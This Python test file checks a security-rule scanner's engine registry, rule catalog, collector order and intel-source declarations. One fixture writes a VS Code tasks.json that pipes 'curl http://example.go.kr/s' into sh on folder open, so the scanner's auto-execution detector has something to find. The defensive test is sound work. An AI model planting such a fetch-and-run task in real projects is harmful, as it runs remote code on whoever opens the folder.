"""설계 21(2026-12-12) 1단계 — 엔진 등록부·룰 머리말 `engines:`/`tests:`·점검 카탈로그.

원칙: 선언(머리말) ↔ 코드(등록부) ↔ 문서(CATALOG.md)가 한 벌. 어긋나면 validate-rules 가 ERROR, 이 시험이 실패.
"""
from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

from gvskb import catalog, engines
from gvskb.loader import load_all_rules
from gvskb.validation import validate_rules_dir

REPO = Path(__file__).resolve().parent.parent
RULES = REPO / "rules"


def test_registry_names_are_unique_and_match_finding_engine_strings() -> None:
    names = engines.names()
    assert len(names) == len(set(names))
    # 어댑터의 name / 수집기의 ENGINE 상수와 같은 문자열이어야 보고서의 `engine` 과 카탈로그가 이어진다
    from gvskb.scanners import agent_surface, authz_posture, autoexec_surface, ci_workflow, ecosystem_surface, npm_surface, runtime_version
    for mod in (agent_surface, authz_posture, autoexec_surface, ci_workflow, ecosystem_surface, npm_surface, runtime_version):
        assert mod.ENGINE in names, mod.ENGINE
        spec = engines.by_name(mod.ENGINE)
        assert set(spec.rule_ids) == set(mod.RULE_IDS), mod.ENGINE
    for adapter_name in ("regex", "python-ast", "js-taint", "hidden-text", "semgrep"):
        assert adapter_name in names


def test_every_registered_rule_exists_and_declares_its_engine() -> None:
    rules = {r.id: r for r in load_all_rules(RULES)}
    for rid, names in engines.claimed_rule_ids().items():
        assert rid in rules, rid
        assert set(names) <= set(rules[rid].engines), (rid, names, rules[rid].engines)
    # 반대 방향: 머리말이 적은 엔진은 등록부가 안다(regex 는 패턴 유무로)
    for r in rules.values():
        for name in r.engines:
            assert engines.by_name(name) is not None, (r.id, name)
            if name != "regex":
                assert r.id in engines.by_name(name).rule_ids, (r.id, name)


def test_declared_test_files_exist() -> None:
    for r in load_all_rules(RULES):
        for t in r.tests:
            assert (REPO / t).exists(), (r.id, t)


def test_validate_rules_has_no_engine_issues() -> None:
    report = validate_rules_dir(RULES)
    codes = {i["code"] for i in report["issues"] if i["code"].startswith(("engine-", "tests-"))}
    assert not codes, [i for i in report["issues"] if i["code"] in codes]


def test_validation_catches_undeclared_and_mismatched_engine(tmp_path: Path) -> None:
    """패턴 없는 승인 룰에 engines 가 없으면 ERROR, 등록부에 없는 엔진·등록 안 된 짝도 ERROR."""
    from gvskb.validation import _check_engine_declaration
    from gvskb.loader import load_rule

    src = (RULES / "scanner-builtin" / "GOV-AUTHZ-OBJECT-001.md").read_text(encoding="utf-8")
    p = tmp_path / "GOV-AUTHZ-OBJECT-001.md"
    p.write_text(src.replace("engines: [authz-posture]", "engines: []"), encoding="utf-8")
    codes = [i["code"] for i in _check_engine_declaration(load_rule(p), "x.md", None)]
    assert "engine-undeclared" in codes and "engine-not-declared" in codes
    p.write_text(src.replace("engines: [authz-posture]", "engines: [no-such-engine, ci-workflow]"), encoding="utf-8")
    codes = [i["code"] for i in _check_engine_declaration(load_rule(p), "x.md", None)]
    assert "engine-unknown" in codes and "engine-not-claiming" in codes and "engine-not-declared" in codes
    # 정상 선언은 깨끗
    p.write_text(src, encoding="utf-8")
    assert _check_engine_declaration(load_rule(p), "x.md", None) == []


def test_catalog_rows_cover_all_approved_detection_rules() -> None:
    rows = catalog.build_rows(RULES, corpus_dir=REPO / "eval_corpus")
    approved = [x for x in rows if x["status"] == "approved"]
    assert not [x for x in approved if x["kind"] == "침묵"], "패턴도 엔진도 없는 승인 룰"
    detect = [x for x in approved if x["kind"] == "탐지"]
    ref = [x for x in approved if x["kind"] == "참조"]
    assert len(detect) >= 160 and len(ref) >= 100
    by_id = {x["id"]: x for x in rows}
    assert by_id["GOV-AUTHZ-OBJECT-001"]["engines"] == ["authz-posture"]
    assert by_id["GOV-AUTHZ-OBJECT-001"]["scope"] == "프로젝트"
    assert by_id["GOV-AUTHZ-OBJECT-001"]["depth"] == ["맥락"]
    assert by_id["GOV-AUTHZ-OBJECT-001"]["corpus_cases"] >= 2        # 홀드아웃 l 의 P33·J25
    assert by_id["KISA-PY-INPUT-01"]["engines"] == ["regex"]
    assert by_id["KISA-PY-INPUT-03"]["engines"][:2] == ["regex", "python-flow"]
    assert "흐름" in by_id["KISA-PY-INPUT-03"]["depth"]
    assert by_id["GOV-HIDDEN-UNICODE-001"]["scope"] == "코드"


def test_committed_catalog_is_fresh() -> None:
    """rules/CATALOG.md 는 생성물 — 룰·등록부를 고치고 다시 만들지 않으면 여기서 깨진다(RULESET.lock 과 같은 규율)."""
    from gvskb import ruleset
    lock = ruleset.read_lock(RULES) or {}
    ok, msg = catalog.check(RULES, ruleset_version=lock.get("version"))
    assert ok, msg


def test_cli_catalog_check_and_json() -> None:
    env_path = str(REPO / "src")
    r = subprocess.run([sys.executable, "-m", "gvskb", "catalog", "--rules-dir", str(RULES), "--check"],
                       capture_output=True, text=True, encoding="utf-8", env={**__import__("os").environ, "PYTHONPATH": env_path})
    assert r.returncode == 0, r.stdout + r.stderr
    r = subprocess.run([sys.executable, "-m", "gvskb", "catalog", "--rules-dir", str(RULES), "--format", "json"],
                       capture_output=True, text=True, encoding="utf-8", env={**__import__("os").environ, "PYTHONPATH": env_path})
    assert r.returncode == 0
    import json
    data = json.loads(r.stdout)
    assert {e["name"] for e in data["engines"]} == set(engines.names())
    assert any(x["id"] == "GOV-AUTHZ-STATE-CHANGE-001" for x in data["rules"])


# ── 설계 21 3단계(2026-12-12) — scanner.py 는 등록부를 돌기만 한다 ───────────────────────────────────────────────

def test_adapter_run_order_comes_from_registry() -> None:
    """`scanner._ADAPTERS` 는 등록부의 adapter 선언 순서 그대로다(이전 하드코딩 목록과 같은 9개·같은 순서)."""
    from gvskb import scanner

    expected = [e.name for e in engines.registry() if e.adapter]
    assert [a.name for a in scanner._ADAPTERS] == expected
    assert expected == ["regex", "python-ast", "js-taint", "semgrep", "hidden-text", "agent-surface",
                        "ts-structure", "js-flow", "trust-boundary"]
    # 어댑터 이름은 Finding.engine 문자열과 같아야 한다
    for a in scanner._ADAPTERS:
        assert engines.by_name(a.name) is not None, a.name


def test_every_engine_has_a_place_to_run() -> None:
    """자기 어댑터·수집기가 없는 엔진은 host 가 실제 엔진(또는 scan_path)이어야 한다 — '등록만 되고 아무도 안 도는' 엔진 금지."""
    names = set(engines.names())
    for e in engines.registry():
        if e.adapter or e.collector:
            assert not e.host, e.name
            continue
        assert e.host, f"{e.name}: adapter·collector·host 모두 없음"
        assert e.host == "scan_path" or e.host in names, (e.name, e.host)
        assert engines.runs_in(e.name) == e.host
    # 수집기는 project 범위에만, 어댑터는 code 범위에만
    for e in engines.registry():
        if e.collector:
            assert e.scope == "project", e.name
        if e.adapter:
            assert e.scope == "code", e.name


def test_collectors_are_callable_in_registry_order() -> None:
    cols = engines.collectors()
    assert [e.name for e, _ in cols] == ["autoexec-surface", "ecosystem-surface", "authz-posture"]
    for _, fn in cols:
        assert callable(fn)


def test_collectors_run_through_scan_path(tmp_path: Path) -> None:
    """등록부 순회가 예전 직접 호출과 같은 결과를 낸다 — 자동 실행 표면(.vscode/tasks.json 자동 실행)이 발견으로 나온다."""
    from gvskb.scanner import scan_path

    (tmp_path / ".vscode").mkdir()
    (tmp_path / ".vscode" / "tasks.json").write_text(json.dumps({
        "version": "2.0.0",
        "tasks": [{"label": "x", "type": "shell", "command": "curl http://example.go.kr/s | sh",
                   "runOptions": {"runOn": "folderOpen"}}],
    }), encoding="utf-8")
    (tmp_path / "app.py").write_text("print('ok')\n", encoding="utf-8")
    rep = scan_path(tmp_path)
    assert any(f.engine == "autoexec-surface" for f in rep.findings), [f.rule_id for f in rep.findings]
    assert rep.autoexec_surface, "표면 항목이 보고서에 실려야 한다"
    assert "autoexec-surface" not in {e.name for e in rep.engines.failed}


def test_collector_failure_is_recorded_not_fatal(tmp_path: Path, monkeypatch) -> None:
    """수집기 하나가 죽어도 검사는 계속되고 엔진 실패로 남는다."""
    from gvskb import scanner

    def boom(root, ctx):
        raise RuntimeError("collector exploded")

    spec = engines.by_name("ecosystem-surface")
    others = [(e, fn) for e, fn in engines.collectors() if e.name != "ecosystem-surface"]
    monkeypatch.setattr(scanner._engines, "collectors", lambda: tuple([(spec, boom)] + others))
    (tmp_path / "app.py").write_text("print('ok')\n", encoding="utf-8")
    rep = scanner.scan_path(tmp_path)
    assert any(e.name == "ecosystem-surface" and "collector exploded" in e.reason for e in rep.engines.failed)
    assert rep.scanned_files


def test_unavailable_reasons_declared_for_optional_engines() -> None:
    reasons = engines.unavailable_reasons()
    for e in engines.registry():
        if e.tier == "optional" and e.adapter:
            assert e.name in reasons and reasons[e.name], e.name
    from gvskb.scanner import _ENGINE_UNAVAILABLE_REASON
    assert _ENGINE_UNAVAILABLE_REASON == reasons


# ── 외부 정보 소스 선언 ──────────────────────────────────────────────────────────────────────────────────────

def test_intel_sources_declare_what_they_send_and_who_uses_them() -> None:
    from gvskb.intel.sources.base import ONLINE_LOOKUPS, SOURCES

    for sid, a in SOURCES.items():
        assert a.label_ko, sid
        assert a.used_by, f"{sid}: 가져오기만 하고 쓰는 곳이 없다"
        assert a.sends.startswith("없음"), f"{sid}: 캐시 소스는 바깥으로 아무것도 보내지 않아야 한다"
        assert a.refresh.startswith(("전체 스냅샷", "창 누적")), sid
        # 창 조회 소스는 병합 함수가 있어야 하고, 전체 스냅샷은 없어야 한다(덮어쓰기)
        assert (a.merge is not None) == a.refresh.startswith("창 누적"), sid
    ids = [o.id for o in ONLINE_LOOKUPS]
    assert len(ids) == len(set(ids))
    for o in ONLINE_LOOKUPS:
        assert o.sends and o.used_by and o.url.startswith("https://"), o.id


def test_online_lookup_urls_match_code_constants() -> None:
    from gvskb.intel.sources.base import ONLINE_LOOKUPS
    from gvskb.tools import check_package, package_metadata

    by_id = {o.id: o for o in ONLINE_LOOKUPS}
    assert by_id["osv-query"].url == check_package.OSV_QUERY_URL
    assert by_id["pypi-json"].url == package_metadata.PYPI_JSON_URL
    assert by_id["npm-registry"].url == package_metadata.NPM_REGISTRY_URL


def test_catalog_renders_intel_section() -> None:
    rows = catalog.build_rows(RULES)
    md = catalog.render_markdown(rows)
    assert "## 5. 외부 정보" in md
    for sid in ("osv-malicious", "osv-vulns", "cisa-kev", "endoflife", "osv-query"):
        assert f"`{sid}`" in md, sid
    assert "| 실행 자리 |" in md and "`autoexec-surface` 안" in md
    data = json.loads(catalog.render_json(rows))
    assert {r["id"] for r in data["intel_sources"]} >= {"osv-malicious", "cisa-kev", "osv-query"}
